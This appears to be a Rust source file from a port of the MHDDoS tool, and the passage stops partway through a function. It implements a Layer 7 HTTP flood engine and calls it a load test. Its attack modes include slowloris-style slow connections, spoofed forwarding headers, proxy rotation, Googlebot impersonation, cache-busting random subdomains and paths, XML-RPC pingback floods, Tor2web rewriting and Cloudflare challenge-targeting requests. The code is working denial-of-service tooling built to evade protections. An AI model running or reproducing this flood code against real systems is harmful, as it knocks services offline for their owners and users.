//! Layer 7 flood loop: `reqwest` for most methods, raw TCP for HTTP `SLOW`.

use crate::error::{MhdosError, Result};
use crate::proxy::ProxyPool;
use crate::stats::FloodStats;
use crate::util::{rand_hex_bytes, rand_str, spoof_header_block};
use crate::L7Method;
use reqwest::header::{HeaderMap, HeaderName, HeaderValue, REFERER};
use reqwest::{Client, Method, Url};
use std::net::IpAddr;
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::time::sleep;
use tracing::debug;

/// Legacy `STOMP` path segment (ASCII `\xNN` literals, not binary escapes).
const STOMP_HEX_PATH: &str = include_str!("../../assets/stomp_hex_path.txt");
const STOMP_BROWSER_TAIL: &str = concat!(
    "Accept-Encoding: gzip, deflate, br\r\n",
    "Accept-Language: en-US,en;q=0.9\r\n",
    "Cache-Control: max-age=0\r\n",
    "Connection: keep-alive\r\n",
    "Sec-Fetch-Dest: document\r\n",
    "Sec-Fetch-Mode: navigate\r\n",
    "Sec-Fetch-Site: none\r\n",
    "Sec-Fetch-User: ?1\r\n",
    "Sec-Gpc: 1\r\n",
    "Pragma: no-cache\r\n",
    "Upgrade-Insecure-Requests: 1\r\n\r\n",
);

const TOR2WEB_SUFFIXES: &[&str] = &[
    "onion.city",
    "onion.cab",
    "tor2web.org",
    "onion.ws",
    "onion.ly",
];

const BOT_UAS: &[&str] = &[
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (compatible; Yahoo! Slurp; http://help.yahoo.com/help/us/ysearch/slurp)",
];

/// Keep in sync with `DEFAULT_MAX_CONCURRENCY` in `main.rs` (pool idle should not exceed validated worker cap).
const MAX_L7_WORKERS: usize = 4096;

/// Size the connection pool like `lab-http-hammer` (`pool_max_idle_per_host(concurrency)`): enough idle
/// sockets per host for worker count, with a floor for low-concurrency runs. Capped at [`MAX_L7_WORKERS`].
pub(crate) fn pool_max_idle_per_host_for_workers(workers: usize) -> usize {
    workers.clamp(64, MAX_L7_WORKERS)
}

#[derive(Debug)]
pub struct L7Config {
    pub targets: Vec<Url>,
    pub method: L7Method,
    pub workers: usize,
    pub duration: Duration,
    pub rpc: u32,
    pub rps_cap: Option<u64>,
    pub insecure_tls: bool,
    pub allow_slow_https: bool,
    pub mtls_cert_pem: Option<Vec<u8>>,
    pub mtls_key_pem: Option<Vec<u8>>,
    /// Fixed payload for POST-style methods when set (cheap `Bytes::clone` per request; zeros).
    pub upload_body: Option<bytes::Bytes>,
    pub useragents: Vec<String>,
    pub referers: Vec<String>,
    pub proxies: Option<ProxyPool>,
    /// Inner GET tasks per KILLER outer step (clamped 1..=256 in CLI).
    pub killer_fanout: usize,
    /// `bombardier` executable for BOMB (PATH or absolute).
    pub bombardier_path: PathBuf,
    /// Optional: stdout from this command (first line = `Cookie` header value) prepended to CFB GETs.
    pub cfb_helper_path: Option<PathBuf>,
}

#[derive(Debug)]
pub struct LoadTestConfig {
    pub l7: L7Config,
}

#[derive(Debug, Clone)]
pub struct PreflightResult {
    pub url: Url,
    pub status: Option<u16>,
    pub error: Option<String>,
}

pub(crate) mod payload {
    use crate::util::spoof_header_block;
    use crate::L7Config;
    use reqwest::Url;

    pub fn http_host_value(u: &Url) -> String {
        let host = u.host_str().unwrap_or("");
        match u.port() {
            Some(p) => format!("{host}:{p}"),
            None => host.to_string(),
        }
    }

    pub fn pick(v: &[String]) -> &str {
        &v[fastrand::usize(..v.len())]
    }

    pub fn build_raw_get_payload(
        method: &str,
        path_and_query: &str,
        http_ver: &str,
        authority: &str,
        target: &Url,
        cfg: &L7Config,
    ) -> Vec<u8> {
        let ua = pick(&cfg.useragents);
        let referer = format!(
            "{}{}",
            pick(&cfg.referers),
            urlencoding::encode(target.as_str())
        );
        let spoof = spoof_header_block(authority);
        format!(
            "{method} {path_and_query} HTTP/{http_ver}\r\n\
         Accept-Encoding: gzip, deflate, br\r\n\
         Accept-Language: en-US,en;q=0.9\r\n\
         Cache-Control: max-age=0\r\n\
         Connection: keep-alive\r\n\
         Host: {authority}\r\n\
         User-Agent: {ua}\r\n\
         Referer: {referer}\r\n\
         {spoof}\r\n"
        )
        .into_bytes()
    }
}

use payload::{build_raw_get_payload, http_host_value, pick};

pub async fn run_load_test(
    cfg: LoadTestConfig,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    run_l7_flood(cfg.l7, stats, running).await
}

pub async fn run_l7_flood(
    cfg: L7Config,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    if cfg.useragents.is_empty() {
        return Err(MhdosError::EmptyUserAgents);
    }
    if cfg.referers.is_empty() {
        return Err(MhdosError::EmptyReferers);
    }
    if cfg.targets.is_empty() {
        return Err(MhdosError::EmptyTargetList);
    }
    if cfg.workers == 0 {
        return Ok(());
    }

    let clients = build_client_pool(&cfg)?;
    let deadline = Instant::now() + cfg.duration;
    let cfg = Arc::new(cfg);

    let mut handles = Vec::new();
    for w in 0..cfg.workers {
        let client = clients[w % clients.len()].clone();
        let stats = stats.clone();
        let running = running.clone();
        let c = cfg.clone();
        handles.push(tokio::spawn(async move {
            worker_loop(w, client, c, stats, running, deadline).await;
        }));
    }

    for h in handles {
        let _ = h.await;
    }
    running.store(false, Ordering::Relaxed);
    Ok(())
}

pub async fn run_preflight(cfg: &L7Config) -> Vec<PreflightResult> {
    let client = match build_one_client(
        None,
        cfg.insecure_tls,
        cfg.mtls_cert_pem.as_deref(),
        cfg.mtls_key_pem.as_deref(),
        64,
        false,
    ) {
        Ok(c) => c,
        Err(e) => {
            return cfg
                .targets
                .iter()
                .map(|u| PreflightResult {
                    url: u.clone(),
                    status: None,
                    error: Some(e.to_string()),
                })
                .collect();
        }
    };
    let client = Arc::new(client);
    let mut out = Vec::new();
    for t in &cfg.targets {
        let res = client.get(t.clone()).send().await;
        match res {
            Ok(r) => out.push(PreflightResult {
                url: t.clone(),
                status: Some(r.status().as_u16()),
                error: None,
            }),
            Err(e) => out.push(PreflightResult {
                url: t.clone(),
                status: None,
                error: Some(e.to_string()),
            }),
        }
    }
    out
}

fn build_client_pool(cfg: &L7Config) -> Result<Vec<Arc<Client>>> {
    let idle = pool_max_idle_per_host_for_workers(cfg.workers);
    let mut out = Vec::new();
    if let Some(pool) = &cfg.proxies {
        for i in 0..pool.len() {
            out.push(Arc::new(build_one_client(
                Some(pool.get(i)),
                cfg.insecure_tls,
                cfg.mtls_cert_pem.as_deref(),
                cfg.mtls_key_pem.as_deref(),
                idle,
                false,
            )?));
        }
    } else {
        out.push(Arc::new(build_one_client(
            None,
            cfg.insecure_tls,
            cfg.mtls_cert_pem.as_deref(),
            cfg.mtls_key_pem.as_deref(),
            idle,
            false,
        )?));
    }
    Ok(out)
}

pub(crate) fn build_one_client(
    proxy: Option<&reqwest::Proxy>,
    insecure_tls: bool,
    mtls_cert_pem: Option<&[u8]>,
    mtls_key_pem: Option<&[u8]>,
    pool_max_idle_per_host: usize,
    cookie_store: bool,
) -> std::result::Result<Client, reqwest::Error> {
    let mut b = Client::builder()
        .timeout(Duration::from_secs(120))
        .pool_max_idle_per_host(pool_max_idle_per_host)
        .http2_adaptive_window(true)
        .tcp_nodelay(true)
        .http1_title_case_headers()
        .cookie_store(cookie_store);
    if insecure_tls {
        b = b.danger_accept_invalid_certs(true);
    }
    if let Some(p) = proxy {
        b = b.proxy(p.clone());
    }
    if let (Some(cert), Some(key)) = (mtls_cert_pem, mtls_key_pem) {
        let mut combined = Vec::with_capacity(cert.len() + key.len() + 2);
        combined.extend_from_slice(cert);
        combined.extend_from_slice(b"\n");
        combined.extend_from_slice(key);
        let id = reqwest::Identity::from_pem(&combined)?;
        b = b.identity(id);
    }
    b.build()
}

async fn worker_loop(
    id: usize,
    client: Arc<Client>,
    cfg: Arc<L7Config>,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
    deadline: Instant,
) {
    let per_worker_sleep = cfg
        .rps_cap
        .map(|global| ((cfg.workers as f64) / (global.max(1) as f64)).max(0.0))
        .and_then(|secs| {
            if secs > 0.0 {
                Some(Duration::from_secs_f64(secs))
            } else {
                None
            }
        });
    let mut rr = id % cfg.targets.len();

    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        let target = &cfg.targets[rr % cfg.targets.len()];
        rr = rr.wrapping_add(1);
        if cfg.method == L7Method::Slow {
            let result = if target.scheme() == "https" {
                if !cfg.allow_slow_https {
                    debug!("SLOW over HTTPS requires --allow-slow-https; worker idle");
                    sleep(Duration::from_secs(1)).await;
                    continue;
                }
                crate::l7::slow_tls::slow_tls(target, &cfg, &stats, &running, deadline).await
            } else {
                slow_http(target, &cfg, &stats, &running, deadline).await
            };
            if let Err(e) = result {
                debug!(error = %e, "slow request error");
                stats.record_error();
            }
            continue;
        }

        let work_url = if cfg.method == L7Method::Tor {
            tor_rewritten_url(target)
        } else {
            target.clone()
        };

        #[cfg(feature = "challenge-bypass")]
        {
            use crate::l7::challenge;
            match cfg.method {
                L7Method::Bypass => {
                    if let Err(e) =
                        challenge::run_bypass_round(id, &work_url, &cfg, &stats, &running, deadline)
                            .await
                    {
                        debug!(error = %e, "bypass");
                        stats.record_error();
                    }
                    if let Some(d) = per_worker_sleep {
                        sleep(d).await;
                    }
                    continue;
                }
                L7Method::Dgb => {
                    if let Err(e) =
                        challenge::run_dgb_round(id, &work_url, &cfg, &stats, &running, deadline)
                            .await
                    {
                        debug!(error = %e, "dgb");
                        stats.record_error();
                    }
                    if let Some(d) = per_worker_sleep {
                        sleep(d).await;
                    }
                    continue;
                }
                L7Method::Cfb => {
                    if let Err(e) =
                        challenge::run_cfb_round(id, &work_url, &cfg, &stats, &running, deadline)
                            .await
                    {
                        debug!(error = %e, "cfb");
                        stats.record_error();
                    }
                    if let Some(d) = per_worker_sleep {
                        sleep(d).await;
                    }
                    continue;
                }
                L7Method::Bomb => {
                    if let Err(e) =
                        challenge::run_bomb_round(id, &work_url, &cfg, &stats, &running, deadline)
                            .await
                    {
                        debug!(error = %e, "bomb");
                        stats.record_error();
                    }
                    if let Some(d) = per_worker_sleep {
                        sleep(d).await;
                    }
                    continue;
                }
                L7Method::Killer => {
                    challenge::run_killer_round(
                        id,
                        client.clone(),
                        work_url.clone(),
                        cfg.clone(),
                        stats.clone(),
                        running.clone(),
                        deadline,
                    )
                    .await;
                    return;
                }
                _ => {}
            }
        }

        if cfg.method == L7Method::Cfbuam {
            let result =
                crate::l7::slow_tls::cfbuam_tcp_tls(target, &cfg, &stats, &running, deadline).await;
            if let Err(e) = result {
                debug!(error = %e, "cfbuam");
                stats.record_error();
            }
            if let Some(d) = per_worker_sleep {
                sleep(d).await;
            }
            continue;
        }

        if cfg.method == L7Method::Stomp {
            if target.scheme() != "http" {
                debug!("STOMP requires http:// targets");
                stats.record_error();
                sleep(Duration::from_millis(200)).await;
                if let Some(d) = per_worker_sleep {
                    sleep(d).await;
                }
                continue;
            }
            if let Err(e) = exec_stomp_http(target, &cfg, &stats).await {
                debug!(error = %e, "stomp");
                stats.record_error();
            }
            if let Some(d) = per_worker_sleep {
                sleep(d).await;
            }
            continue;
        }

        if cfg.method == L7Method::Bot {
            if let Err(e) = exec_bot_cycle(&client, &work_url, &cfg, &stats).await {
                debug!(error = %e, "bot");
                stats.record_error();
            }
            if let Some(d) = per_worker_sleep {
                sleep(d).await;
            }
            continue;
        }

        if cfg.method == L7Method::Downloader {
            for _ in 0..cfg.rpc {
                if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
                    return;
                }
                if let Err(e) = exec_downloader(&client, &work_url, &cfg, &stats).await {
                    debug!(error = %e, "downloader");
                    stats.record_error();
                }
                if let Some(d) = per_worker_sleep {
                    sleep(d).await;
                }
            }
            continue;
        }

        if cfg.method == L7Method::Avb {
            let delay = Duration::from_secs_f64((f64::from(cfg.rpc) / 1000.0).max(1.0));
            for _ in 0..cfg.rpc {
                if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
                    return;
                }
                sleep(delay).await;
                if let Err(e) = exec_get(&client, &work_url, &cfg, &stats).await {
                    debug!(error = %e, "avb");
                    stats.record_error();
                }
                if let Some(d) = per_worker_sleep {
                    sleep(d).await;
                }
            }
            continue;
        }

        if cfg.method == L7Method::Ovh {
            let burst = cfg.rpc.clamp(1, 5);
            for _ in 0..burst {
                if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
                    return;
                }
                if let Err(e) = exec_get(&client, &work_url, &cfg, &stats).await {
                    debug!(error = %e, "ovh");
                    stats.record_error();
                }
                if let Some(d) = per_worker_sleep {
                    sleep(d).await;
                }
            }
            continue;
        }

        for _ in 0..cfg.rpc {
            if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
                return;
            }
            let result = match cfg.method {
                L7Method::Get => exec_get(&client, &work_url, &cfg, &stats).await,
                L7Method::Post => exec_post(&client, &work_url, &cfg, &stats).await,
                L7Method::Head => exec_head(&client, &work_url, &cfg, &stats).await,
                L7Method::Pps => exec_pps(&client, &work_url, &cfg, &stats).await,
                L7Method::Null => exec_null(&client, &work_url, &cfg, &stats).await,
                L7Method::Cookie => exec_cookie(&client, &work_url, &cfg, &stats).await,
                L7Method::Even => exec_even(&client, &work_url, &cfg, &stats).await,
                L7Method::Rhex => exec_rhex(&client, &work_url, &cfg, &stats).await,
                L7Method::Dyn => exec_dyn(&client, &work_url, &cfg, &stats).await,
                L7Method::Stress => exec_stress(&client, &work_url, &cfg, &stats).await,
                L7Method::Xmlrpc => exec_xmlrpc(&client, &work_url, &cfg, &stats).await,
                L7Method::Apache => exec_apache(&client, &work_url, &cfg, &stats).await,
                L7Method::Gsb => exec_gsb(&client, &work_url, &cfg, &stats).await,
                L7Method::Tor => exec_get(&client, &work_url, &cfg, &stats).await,
                L7Method::Slow
                | L7Method::Cfbuam
                | L7Method::Stomp
                | L7Method::Bot
                | L7Method::Downloader
                | L7Method::Avb
                | L7Method::Ovh => unreachable!(),
                #[cfg(feature = "challenge-bypass")]
                L7Method::Bypass
                | L7Method::Dgb
                | L7Method::Cfb
                | L7Method::Bomb
                | L7Method::Killer => unreachable!(),
            };
            if let Err(e) = result {
                debug!(error = %e, "request error");
                stats.record_error();
            }
            if let Some(d) = per_worker_sleep {
                sleep(d).await;
            }
        }
    }
}

async fn slow_http(
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
    running: &AtomicBool,
    deadline: Instant,
) -> Result<()> {
    let host = target
        .host_str()
        .ok_or_else(|| MhdosError::BadProxyLine("URL has no host".to_string()))?;
    let port = target.port_or_known_default().unwrap_or(80);
    let addr = format!("{host}:{port}");
    let mut stream = TcpStream::connect(&addr).await?;
    let authority = http_host_value(target);
    let path_qs = target.path();
    let query = target.query().map(|q| format!("?{q}")).unwrap_or_default();
    let path_and_query = format!("{path_qs}{query}");
    let http_ver = match fastrand::u8(0..3) {
        0 => "1.0",
        1 => "1.1",
        _ => "1.2",
    };
    let payload = build_raw_get_payload("GET", &path_and_query, http_ver, &authority, target, cfg);
    for _ in 0..cfg.rpc {
        if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
            return Ok(());
        }
        stream.write_all(&payload).await?;
        stats.record_send(payload.len() as u64);
    }
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        stream.write_all(&payload).await?;
        stats.record_send(payload.len() as u64);
        let mut one = [0_u8; 1];
        let n = stream.read(&mut one).await.unwrap_or(0);
        if n == 0 {
            break;
        }
        let keep = format!("X-a: {}\r\n", fastrand::u32(1..5000));
        let b = keep.as_bytes();
        stream.write_all(b).await?;
        stats.record_send(b.len() as u64);
        sleep(Duration::from_secs_f64(f64::from(cfg.rpc) / 15.0)).await;
    }
    Ok(())
}

pub(crate) fn common_headers(target: &Url, cfg: &L7Config, null_ua: bool) -> Result<HeaderMap> {
    let mut h = HeaderMap::new();
    let authority = http_host_value(target);
    if !null_ua {
        h.insert(
            reqwest::header::USER_AGENT,
            HeaderValue::from_str(pick(&cfg.useragents))
                .map_err(|e| MhdosError::BadProxyLine(e.to_string()))?,
        );
        let referer = format!(
            "{}{}",
            pick(&cfg.referers),
            urlencoding::encode(target.as_str())
        );
        h.insert(
            REFERER,
            HeaderValue::from_str(&referer).map_err(|e| MhdosError::BadProxyLine(e.to_string()))?,
        );
    } else {
        h.insert(
            reqwest::header::USER_AGENT,
            HeaderValue::from_static("null"),
        );
        h.insert(REFERER, HeaderValue::from_static("null"));
    }
    let spoof = spoof_header_block(&authority);
    for line in spoof.lines() {
        if let Some((k, v)) = line.split_once(':') {
            let name = HeaderName::from_bytes(k.trim().as_bytes())
                .map_err(|e| MhdosError::BadProxyLine(e.to_string()))?;
            let val = HeaderValue::from_str(v.trim())
                .map_err(|e| MhdosError::BadProxyLine(e.to_string()))?;
            h.insert(name, val);
        }
    }
    Ok(h)
}

pub(crate) async fn exec_get(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let req = client
        .get(target.clone())
        .headers(common_headers(target, cfg, false)?)
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

/// GET with optional extra `Cookie` header (CFB helper path; `challenge-bypass` only).
#[cfg_attr(not(feature = "challenge-bypass"), allow(dead_code))]
pub(crate) async fn exec_get_extra_cookie(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
    extra_cookie: Option<&str>,
) -> Result<()> {
    let mut h = common_headers(target, cfg, false)?;
    if let Some(c) = extra_cookie {
        if !c.is_empty() {
            h.insert(
                HeaderName::from_static("cookie"),
                HeaderValue::from_str(c).map_err(|e| MhdosError::BadProxyLine(e.to_string()))?,
            );
        }
    }
    let req = client.get(target.clone()).headers(h).build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_post(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let (body, ctype) = if let Some(ref ub) = cfg.upload_body {
        (
            ub.clone(),
            HeaderValue::from_static("application/octet-stream"),
        )
    } else {
        let s = format!(r#"{{"data":"{}"}}"#, rand_str(32));
        (
            bytes::Bytes::from(s),
            HeaderValue::from_static("application/json"),
        )
    };
    let req = client
        .post(target.clone())
        .headers(common_headers(target, cfg, false)?)
        .header(reqwest::header::CONTENT_TYPE, ctype)
        .body(body.clone())
        .build()?;
    let len = estimate_request_len(&req) + body.len() as u64;
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_head(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let req = client
        .head(target.clone())
        .headers(common_headers(target, cfg, false)?)
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_pps(
    client: &Client,
    target: &Url,
    _cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let req = client.get(target.clone()).build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

fn dyn_target_url(target: &Url) -> Url {
    let mut u = target.clone();
    let Some(host) = u.host_str() else {
        return u;
    };
    if host.parse::<IpAddr>().is_ok() {
        let tag = rand_hex_bytes(4);
        let q = format!("dyn={tag}");
        let new_q = match u.query() {
            Some(ex) => format!("{ex}&{q}"),
            None => q,
        };
        u.set_query(Some(&new_q));
        return u;
    }
    let label = rand_str(6).to_ascii_lowercase();
    let new_host = format!("{label}.{host}");
    let _ = u.set_host(Some(&new_host));
    u
}

fn rhex_path_url(target: &Url) -> Url {
    let mut u = target.clone();
    let hex = rand_hex_bytes(8);
    let p = u.path();
    let new_path = if p.ends_with('/') {
        format!("{p}{hex}")
    } else {
        format!("{p}/{hex}")
    };
    u.set_path(&new_path);
    u
}

fn insert_even_headers(h: &mut HeaderMap) -> Result<()> {
    h.insert(
        HeaderName::from_static("accept"),
        HeaderValue::from_static(
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        ),
    );
    h.insert(
        HeaderName::from_static("accept-language"),
        HeaderValue::from_static("en-US,en;q=0.9"),
    );
    h.insert(
        HeaderName::from_static("dnt"),
        HeaderValue::from_static("1"),
    );
    h.insert(
        HeaderName::from_static("upgrade-insecure-requests"),
        HeaderValue::from_static("1"),
    );
    h.insert(
        HeaderName::from_static("sec-fetch-dest"),
        HeaderValue::from_static("document"),
    );
    h.insert(
        HeaderName::from_static("sec-fetch-mode"),
        HeaderValue::from_static("navigate"),
    );
    h.insert(
        HeaderName::from_static("sec-fetch-site"),
        HeaderValue::from_static("none"),
    );
    h.insert(
        HeaderName::from_static("sec-fetch-user"),
        HeaderValue::from_static("?1"),
    );
    Ok(())
}

async fn exec_cookie(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let mut h = common_headers(target, cfg, false)?;
    let cookie = format!("PHPSESSID={}", rand_str(32));
    h.insert(
        HeaderName::from_static("cookie"),
        HeaderValue::from_str(&cookie).map_err(|e| MhdosError::BadProxyLine(e.to_string()))?,
    );
    let req = client.get(target.clone()).headers(h).build()?;
    let len = estimate_request_len(&req) + cookie.len() as u64;
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_even(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let mut h = common_headers(target, cfg, false)?;
    insert_even_headers(&mut h)?;
    let req = client.get(target.clone()).headers(h).build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_rhex(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let url = rhex_path_url(target);
    let req = client
        .get(url)
        .headers(common_headers(target, cfg, false)?)
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_dyn(client: &Client, target: &Url, cfg: &L7Config, stats: &FloodStats) -> Result<()> {
    let url = dyn_target_url(target);
    let req = client
        .get(url)
        .headers(common_headers(target, cfg, false)?)
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

fn tor_rewritten_url(u: &Url) -> Url {
    let mut o = u.clone();
    let Some(host) = o.host_str() else {
        return o;
    };
    if !host.contains(".onion") {
        return o;
    }
    let suf = TOR2WEB_SUFFIXES[fastrand::usize(..TOR2WEB_SUFFIXES.len())];
    let new_host = host.replace(".onion", &format!(".{suf}"));
    let _ = o.set_host(Some(&new_host));
    o
}

fn stomp_header_block(target: &Url, cfg: &L7Config) -> Result<String> {
    let ua = pick(&cfg.useragents);
    let referer = format!(
        "{}{}",
        pick(&cfg.referers),
        urlencoding::encode(target.as_str())
    );
    let spoof = spoof_header_block(&http_host_value(target));
    Ok(format!(
        "User-Agent: {ua}\r\nReferer: {referer}\r\n{spoof}\r\n"
    ))
}

async fn exec_stomp_http(target: &Url, cfg: &L7Config, stats: &FloodStats) -> Result<()> {
    let hexh = STOMP_HEX_PATH.trim_end();
    let authority = http_host_value(target);
    let hdr = stomp_header_block(target, cfg)?;
    let p1 = format!(
        "GET /{hexh} HTTP/1.1\r\nHost: {authority}/{hexh}\r\n{hdr}{}",
        STOMP_BROWSER_TAIL
    )
    .into_bytes();
    let p2 = format!(
        "GET {authority}/cdn-cgi/l/chk_captcha HTTP/1.1\r\nHost: {hexh}\r\n{hdr}{}",
        STOMP_BROWSER_TAIL
    )
    .into_bytes();
    let host = target
        .host_str()
        .ok_or_else(|| MhdosError::BadProxyLine("URL has no host".to_string()))?;
    let port = target.port_or_known_default().unwrap_or(80);
    let addr = format!("{host}:{port}");
    let mut stream = TcpStream::connect(&addr).await?;
    stream.write_all(&p1).await?;
    stats.record_send(p1.len() as u64);
    let rpc = cfg.rpc.max(1);
    for _ in 0..rpc {
        stream.write_all(&p2).await?;
        stats.record_send(p2.len() as u64);
    }
    Ok(())
}

async fn exec_bot_cycle(
    client: &Client,
    base: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let ua1 = BOT_UAS[fastrand::usize(..BOT_UAS.len())];
    let ua2 = BOT_UAS[fastrand::usize(..BOT_UAS.len())];
    let mut r1 = base.clone();
    r1.set_path("/robots.txt");
    let req = client
        .get(r1.clone())
        .header(reqwest::header::USER_AGENT, ua1)
        .header(reqwest::header::CONNECTION, "Keep-Alive")
        .header(reqwest::header::ACCEPT, "text/plain,text/html,*/*")
        .header(reqwest::header::ACCEPT_ENCODING, "gzip,deflate,br")
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;

    let mut r2 = base.clone();
    r2.set_path("/sitemap.xml");
    let etag = format!("{}-{}", rand_str(9), rand_str(4));
    let req2 = client
        .get(r2)
        .header(reqwest::header::USER_AGENT, ua2)
        .header(reqwest::header::CONNECTION, "Keep-Alive")
        .header(reqwest::header::ACCEPT, "*/*")
        .header(reqwest::header::ACCEPT_ENCODING, "gzip,deflate,br")
        .header("From", "googlebot(at)googlebot.com")
        .header(
            "If-None-Match",
            HeaderValue::from_str(&etag).map_err(|e| MhdosError::BadProxyLine(e.to_string()))?,
        )
        .header("If-Modified-Since", "Sun, 26 Set 2099 06:00:00 GMT")
        .build()?;
    let len2 = estimate_request_len(&req2);
    let started2 = Instant::now();
    let res2 = client.execute(req2).await?;
    stats.record_send(len2);
    stats.record_response(res2.status().as_u16(), started2.elapsed());
    let _ = res2.bytes().await?;

    for _ in 0..cfg.rpc.max(1) {
        exec_get(client, base, cfg, stats).await?;
    }
    Ok(())
}

async fn exec_downloader(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let req = client
        .get(target.clone())
        .headers(common_headers(target, cfg, false)?)
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let bytes = res
        .bytes()
        .await
        .map_err(|e| MhdosError::BadProxyLine(e.to_string()))?;
    for _ in bytes.iter() {
        sleep(Duration::from_millis(10)).await;
    }
    Ok(())
}

async fn exec_stress(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let (body, ctype) = if let Some(ref ub) = cfg.upload_body {
        (
            ub.clone(),
            HeaderValue::from_static("application/octet-stream"),
        )
    } else {
        let s = format!(r#"{{"data":"{}"}}"#, rand_str(512));
        (
            bytes::Bytes::from(s),
            HeaderValue::from_static("application/json"),
        )
    };
    let req = client
        .post(target.clone())
        .headers(common_headers(target, cfg, false)?)
        .header(
            HeaderName::from_static("x-requested-with"),
            HeaderValue::from_static("XMLHttpRequest"),
        )
        .header(reqwest::header::CONTENT_TYPE, ctype)
        .body(body.clone())
        .build()?;
    let len = estimate_request_len(&req) + body.len() as u64;
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_xmlrpc(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let (body, ctype) = if let Some(ref ub) = cfg.upload_body {
        (
            ub.clone(),
            HeaderValue::from_static("application/octet-stream"),
        )
    } else {
        let a = rand_str(64);
        let b = rand_str(64);
        let s = format!(
            "<?xml version='1.0' encoding='iso-8859-1'?><methodCall><methodName>pingback.ping</methodName>\
         <params><param><value><string>{a}</string></value></param>\
         <param><value><string>{b}</string></value></param></params></methodCall>"
        );
        (
            bytes::Bytes::from(s),
            HeaderValue::from_static("application/xml"),
        )
    };
    let req = client
        .post(target.clone())
        .headers(common_headers(target, cfg, false)?)
        .header(
            HeaderName::from_static("x-requested-with"),
            HeaderValue::from_static("XMLHttpRequest"),
        )
        .header(reqwest::header::CONTENT_TYPE, ctype)
        .body(body.clone())
        .build()?;
    let len = estimate_request_len(&req) + body.len() as u64;
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_apache(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let tail: String = (1..1024)
